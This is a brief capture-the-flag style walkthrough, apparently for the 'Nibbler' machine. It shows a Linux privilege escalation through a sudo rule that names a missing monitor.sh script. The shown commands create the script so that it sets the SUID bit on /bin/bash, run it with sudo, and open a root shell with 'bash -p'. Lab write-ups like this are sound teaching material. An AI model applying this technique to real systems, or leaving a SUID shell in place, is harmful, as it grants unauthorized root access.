---
icon: terminal
---

# Sudo (file not found) - Linux Privilege Escalation

We discover a vulnerability related to script execution with sudo privileges.

<figure><img src="../../.gitbook/assets/image (2575).png" alt=""><figcaption></figcaption></figure>

The `monitor.sh` file seems to be impossible, but we can create a script that will be run as root. We start by creating the necessary directories:

```bash
cd /home/nibbler
mkdir personal
cd !$
mkdir stuff
cd !$
```

We place the `monitor.sh` file with the following content:

```bash
chmod u+s /bin/bash
```

We then run the script with sudo privileges:

```bash
sudo /home/nibbler/personal/stuff/monitor.sh
```

This allows you to change the permissions of `/bin/bash` by adding the SUID bit. We then execute the following command to get a shell with root privileges:

```bash
bash -p
```

<figure><img src="../../.gitbook/assets/image (2576).png" alt=""><figcaption></figcaption></figure>
